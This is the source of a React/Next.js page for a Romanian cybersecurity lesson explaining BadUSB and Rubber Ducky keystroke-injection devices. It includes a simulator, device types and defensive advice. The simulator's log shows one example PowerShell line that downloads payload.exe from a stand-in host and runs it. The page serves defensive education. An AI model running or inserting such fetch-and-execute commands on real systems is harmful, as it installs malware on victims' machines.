"use client";

import React, { useState } from "react";
import Link from "next/link";
import Image from "next/image";
import { motion } from "framer-motion";
import { Inter } from "next/font/google";
import Navbar from "@/src/components/Navbar";
import Footer from "@/components/Footer";
import DiscordModal from "@/src/components/DiscordModal";
import {
  ArrowLeft,
  Usb,
  ShieldCheck,
  Clock,
  Sparkles,
  ChevronRight,
  Terminal,
  Cpu,
  HelpCircle,
  ShieldAlert,
  Keyboard,
  Layers,
  Activity,
  AlertTriangle,
  Lock,
} from "lucide-react";

const inter = Inter({
  subsets: ["latin"],
  weight: ["400", "500", "600", "700", "800", "900"],
  variable: "--font-sans",
});

function ReznexBackgroundLogo() {
  return (
    <div className="fixed inset-0 pointer-events-none z-0 overflow-hidden flex items-center justify-center select-none">
      <div 
        className="absolute inset-0 opacity-[0.015]" 
        style={{
          backgroundImage: `radial-gradient(#000 1px, transparent 1px)`,
          backgroundSize: '32px 32px'
        }}
      />
      <motion.div
        animate={{ rotate: [0, 360], scale: [1, 1.04, 1] }}
        transition={{
          rotate: { duration: 140, repeat: Infinity, ease: "linear" },
          scale: { duration: 16, repeat: Infinity, ease: "easeInOut" },
        }}
        className="w-[800px] h-[800px] sm:w-[1000px] sm:h-[1000px] relative opacity-[0.015] grayscale mix-blend-multiply"
      >
        <Image src="/vercel.svg" alt="Reznex Background" fill priority className="object-contain" />
      </motion.div>
      <div className="absolute top-1/4 left-1/2 -translate-x-1/2 -translate-y-1/2 w-[700px] h-[450px] bg-[#facc15]/8 blur-[160px] rounded-full" />
    </div>
  );
}

export default function LessonBadUsbPage() {
  const [usbInserted, setUsbInserted] = useState(false);
  const [protectionActive, setProtectionActive] = useState(false);

  return (
    <div className={`${inter.variable} min-h-screen bg-[#fcfcfd] text-zinc-950 font-sans selection:bg-[#facc15] selection:text-black relative flex flex-col justify-between`}>
      <ReznexBackgroundLogo />
      <Navbar />

      <main className="relative z-10 pt-28 pb-20 px-4 sm:px-6 max-w-4xl mx-auto w-full flex-1 space-y-10">
        
        {/* TOP BAR */}
        <Link 
          href="/cybersecurity" 
          className="inline-flex items-center gap-2 text-xs font-black text-zinc-500 hover:text-zinc-950 transition-colors"
        >
          <ArrowLeft className="h-4 w-4" />
          <span>Înapoi la toate lecțiile</span>
        </Link>

        {/* HEADER LECȚIE */}
        <div className="space-y-4 border-b border-zinc-200/80 pb-8">
          <div className="flex items-center gap-2 flex-wrap">
            <span className="text-[10px] font-black uppercase tracking-widest bg-zinc-900 text-white px-3 py-1 rounded-full">
              Hardware & Gadgeturi
            </span>
            <div className="flex items-center gap-1.5 text-xs font-bold text-zinc-400">
              <Clock className="h-3.5 w-3.5 text-zinc-500" />
              <span>6 min ghid practic</span>
            </div>
            <span className="text-[10px] font-extrabold text-zinc-600 bg-zinc-100 px-2.5 py-0.5 rounded-full border border-zinc-200/80">
              Nivel: Ușor
            </span>
          </div>

          <h1 className="text-3xl sm:text-5xl font-black text-zinc-950 tracking-tight leading-[1.1]">
            USB-ul 'Troian': Rubber Ducky & BadUSB
          </h1>

          {/* QUOTE BANNER */}
          <div className="pl-4 border-l-4 border-[#facc15] italic font-semibold text-zinc-700 text-sm sm:text-base">
            "Un stick USB care minte calculatorul că este o tastatură hiper-rapidă și scrie comenzi singur."
          </div>

          {/* BOX CE ÎNVEȚI */}
          <div className="rounded-2xl bg-zinc-950 text-white p-5 space-y-2 shadow-md">
            <div className="flex items-center gap-2 text-[#facc15] text-xs font-black uppercase tracking-widest">
              <Lock className="h-4 w-4" />
              <span>Ce înveți din asta:</span>
            </div>
            <p className="text-xs sm:text-sm font-medium text-zinc-200">
              Înțelegi de ce nu trebuie să bagi niciodată în laptop un stick găsit pe stradă.
            </p>
          </div>
        </div>

        {/* MOC 1: SIMULATOR VIZUAL INTERACTIV BADUSB */}
        <div className="space-y-4">
          <div className="flex items-center justify-between">
            <div className="flex items-center gap-2 text-zinc-950 font-black text-lg">
              <Activity className="h-5 w-5 text-zinc-900" />
              <h2>1. Simulator Interactiv: Inserare USB Malicios</h2>
            </div>
            <span className="text-xs font-bold text-zinc-400">Testare în mediu izolat</span>
          </div>

          <div className="rounded-2xl bg-zinc-950 text-white p-5 sm:p-6 space-y-6 shadow-xl border border-zinc-800">
            {/* CONTROALE SIMULATOR */}
            <div className="flex flex-col sm:flex-row items-start sm:items-center justify-between gap-4 border-b border-zinc-800 pb-4">
              <div className="flex items-center gap-2 flex-wrap">
                <button
                  onClick={() => setUsbInserted(!usbInserted)}
                  className={`px-3.5 py-1.5 rounded-full text-xs font-black transition-all ${
                    usbInserted
                      ? "bg-red-600 text-white animate-pulse"
                      : "bg-[#facc15] text-zinc-950 hover:bg-yellow-400"
                  }`}
                >
                  {usbInserted ? "Scoate Stick-ul USB" : "Introduce Stick-ul Găsit"}
                </button>

                <button
                  onClick={() => setProtectionActive(!protectionActive)}
                  className={`px-3.5 py-1.5 rounded-full text-xs font-black transition-all ${
                    protectionActive
                      ? "bg-emerald-500 text-zinc-950"
                      : "bg-zinc-800 text-zinc-400 hover:text-white"
                  }`}
                >
                  {protectionActive ? "Blocare Dispozitive HID: ACTIVĂ" : "Activează Protecție Port USB"}
                </button>
              </div>
            </div>

            {/* FLUXUL DE COMANDĂ */}
            <div className="grid grid-cols-1 sm:grid-cols-3 gap-4 text-center items-center">
              <div className="bg-zinc-900 border border-zinc-800 p-4 rounded-xl space-y-2">
                <Usb className={`h-6 w-6 mx-auto ${usbInserted ? "text-red-500" : "text-zinc-600"}`} />
                <strong className="text-xs font-black text-white block">Stick-ul Rubber Ducky</strong>
                <span className="text-[10px] text-zinc-400 font-mono block">Cip Microcontroler HID</span>
              </div>

              <div className="bg-zinc-900 border border-zinc-800 p-4 rounded-xl space-y-2">
                <Keyboard className={`h-6 w-6 mx-auto ${usbInserted ? "text-[#facc15] animate-bounce" : "text-zinc-600"}`} />
                <strong className="text-xs font-black text-white block">Identificare Sistem</strong>
                <span className="text-[10px] text-zinc-400 font-mono block">Recunoscut ca: Tastatură USB</span>
              </div>

              <div className={`bg-zinc-900 border p-4 rounded-xl space-y-2 transition-all ${
                usbInserted && !protectionActive ? "border-red-600 bg-red-950/20" : "border-zinc-800"
              }`}>
                <Terminal className={`h-6 w-6 mx-auto ${
                  usbInserted && !protectionActive ? "text-red-500" : "text-emerald-400"
                }`} />
                <strong className="text-xs font-black text-white block">Consolă PowerShell</strong>
                <span className={`text-[10px] font-mono font-bold block ${
                  usbInserted && !protectionActive ? "text-red-400" : "text-emerald-400"
                }`}>
                  {usbInserted && !protectionActive ? "EXECUTARE SCRIPT AUTOMAT" : "SISTEM ÎN SIGURANȚĂ"}
                </span>
              </div>
            </div>

            {/* JURNAL EXECUȚIE */}
            <div className="bg-zinc-900/90 border border-zinc-800 p-4 rounded-xl font-mono text-xs">
              <div className="text-[10px] font-black text-zinc-500 uppercase tracking-widest mb-1">Terminal Execuție Tastatură</div>
              {!usbInserted && (
                <span className="text-zinc-400">Niciun dispozitiv conectat la portul USB.</span>
              )}
              {usbInserted && !protectionActive && (
                <div className="text-red-400 space-y-1">
                  <p className="font-bold">INJECTARE VITEZĂ MAXIMĂ: 1000 taste / secundă!</p>
                  <p className="text-zinc-300 text-[11px]">GUI + R -&gt; cmd.exe -&gt; powershell Invoke-WebRequest -Uri malicios.com -OutFile payload.exe -&gt; Start-Process payload.exe</p>
                </div>
              )}
              {usbInserted && protectionActive && (
                <div className="text-emerald-400 space-y-1">
                  <p className="font-bold">DISPOZITIV NOU BLOCAT: Tastatură neautorizată identificată!</p>
                  <p className="text-zinc-300 text-[11px]">Sistemul a cerut confirmarea utilizatorului înainte de a permite introducerea de comenzi text.</p>
                </div>
              )}
            </div>
          </div>
        </div>

        {/* MOC 2: CUM FUNCȚIONEAZĂ ATACUL BADUSB */}
        <div className="space-y-4">
          <div className="flex items-center gap-2 text-zinc-950 font-black text-lg">
            <HelpCircle className="h-5 w-5 text-zinc-900" />
            <h2>2. De ce antivirusul nu blochează un Rubber Ducky?</h2>
          </div>

          <p className="text-xs sm:text-sm font-semibold text-zinc-600 leading-relaxed">
            Marea problemă a securității hardware este încrederea oarbă pe care calculatoarele o au în dispozitivele de introducere date:
          </p>

          <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
            <div className="rounded-2xl bg-white border border-zinc-200 p-4 space-y-2 shadow-2xs">
              <div className="flex items-center gap-2 border-b border-zinc-100 pb-2">
                <Keyboard className="h-4 w-4 text-zinc-900" />
                <span className="text-xs font-black text-zinc-950">Dispozitiv de Tip HID (Human Interface Device)</span>
              </div>
              <p className="text-xs text-zinc-600 font-semibold leading-relaxed">
                Calculatoarele acceptă instantaneu orice tastatură fără să ceară drivere speciale sau permisiuni de administrator.
              </p>
            </div>

            <div className="rounded-2xl bg-white border border-zinc-200 p-4 space-y-2 shadow-2xs">
              <div className="flex items-center gap-2 border-b border-zinc-100 pb-2">
                <Terminal className="h-4 w-4 text-zinc-900" />
                <span className="text-xs font-black text-zinc-950">Viteză Supraumana de Tastare</span>
              </div>
              <p className="text-xs text-zinc-600 font-semibold leading-relaxed">
                Aparatul tastează comenzi complexe în linia de comandă (PowerShell / Terminal) în doar câteva milisecunde de la introducere.
              </p>
            </div>
          </div>
        </div>

        {/* MOC 3: HARDWARE-UL FOLOSIT */}
        <div className="space-y-4">
          <div className="flex items-center gap-2 text-zinc-950 font-black text-lg">
            <Cpu className="h-5 w-5 text-zinc-900" />
            <h2>3. Tipuri de Dispozitive BadUSB</h2>
          </div>

          <div className="rounded-2xl bg-white border border-zinc-200 p-5 shadow-2xs space-y-4">
            <div className="grid grid-cols-1 sm:grid-cols-3 gap-3 text-xs font-bold">
              <div className="bg-zinc-50 border border-zinc-200/80 p-3 rounded-xl space-y-1">
                <span className="text-[10px] font-black text-zinc-400 block">DEDICAT</span>
                <span className="block text-zinc-950">USB Rubber Ducky</span>
                <p className="text-[10px] text-zinc-500 font-medium">Dispozitiv creat special pentru teste de penetrare care arată exact ca un stick de memorie obișnuit.</p>
              </div>

              <div className="bg-zinc-50 border border-zinc-200/80 p-3 rounded-xl space-y-1">
                <span className="text-[10px] font-black text-zinc-400 block">MICROCONTROLER</span>
                <span className="block text-zinc-950">Digispark ATTiny85 / Raspberry Pi Zero</span>
                <p className="text-[10px] text-zinc-500 font-medium">Plăci electronice de dezvoltare extrem de ieftine care pot fi programate să acționeze ca tastaturi automate.</p>
              </div>

              <div className="bg-zinc-50 border border-zinc-200/80 p-3 rounded-xl space-y-1">
                <span className="text-[10px] font-black text-zinc-400 block">MULTIFUNCȚIONAL</span>
                <span className="block text-zinc-950">Flipper Zero / Cabluri O.MG</span>
                <p className="text-[10px] text-zinc-500 font-medium">Cabluri de încărcare aparent normale care ascund un cip intern capabil să injecteze comenzi wireless.</p>
              </div>
            </div>
          </div>
        </div>

        {/* MOC 4: CUM TE APERI */}
        <div className="space-y-4">
          <div className="flex items-center gap-2 text-zinc-950 font-black text-lg">
            <ShieldCheck className="h-5 w-5 text-zinc-900" />
            <h2>4. Reguli de Aur pentru Securitatea Porturilor USB</h2>
          </div>

          <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
            <div className="rounded-2xl bg-zinc-950 text-white p-4 space-y-2">
              <div className="flex items-center gap-2 border-b border-zinc-800 pb-2">
                <ShieldCheck className="h-4 w-4 text-[#facc15]" />
                <span className="text-xs font-black text-white">Nu introduceți stick-uri necunoscute</span>
              </div>
              <p className="text-xs text-zinc-300 font-semibold leading-relaxed">
                Rata de succes a atacurilor bazate pe "Social Engineering" (lăsarea de stick-uri în parcări sau birouri) este de peste 60%.
              </p>
            </div>

            <div className="rounded-2xl bg-zinc-950 text-white p-4 space-y-2">
              <div className="flex items-center gap-2 border-b border-zinc-800 pb-2">
                <ShieldAlert className="h-4 w-4 text-[#facc15]" />
                <span className="text-xs font-black text-white">Folosiți USB Condoms / Blocate software</span>
              </div>
              <p className="text-xs text-zinc-300 font-semibold leading-relaxed">
                Pentru încărcarea telefonului în locuri publice, folosiți un adaptor care taie pinii de date și permite doar trecerea curentului electric.
              </p>
            </div>
          </div>

          <div className="bg-amber-50 border border-amber-200/80 text-amber-950 p-4 rounded-xl text-xs font-semibold flex items-start gap-3 shadow-2xs">
            <AlertTriangle className="h-5 w-5 text-amber-600 shrink-0 mt-0.5" />
            <div>
              <strong>Avertisment:</strong> Niciun antivirus clasic nu poate opri un dispozitiv BadUSB în secunda conectării, deoarece comanda este privită ca o tastare legitimă a utilizatorului.
            </div>
          </div>
        </div>

        {/* BARA DE NAVIGARE LECȚIE URMĂTOARE */}
        <div className="pt-6 border-t border-zinc-200/80 flex items-center justify-between">
          <Link
            href="/cybersecurity/deauth"
            className="inline-flex items-center gap-2 text-xs font-black text-zinc-500 hover:text-zinc-950 transition-colors"
          >
            <ArrowLeft className="h-4 w-4" />
            <span>Lecția 6: Deautentificare Wi-Fi</span>
          </Link>

          <Link
            href="/cybersecurity/radio-signal"
            className="inline-flex items-center gap-2 bg-zinc-950 text-white px-5 py-3 rounded-full text-xs font-black hover:bg-zinc-800 transition-all shadow-md hover:scale-105"
          >
            <span>Următoarea Lecție: Semnale Radio</span>
            <ChevronRight className="h-4 w-4 text-[#facc15]" />
          </Link>
        </div>

      </main>

      <Footer />
      <DiscordModal />
    </div>
  );
}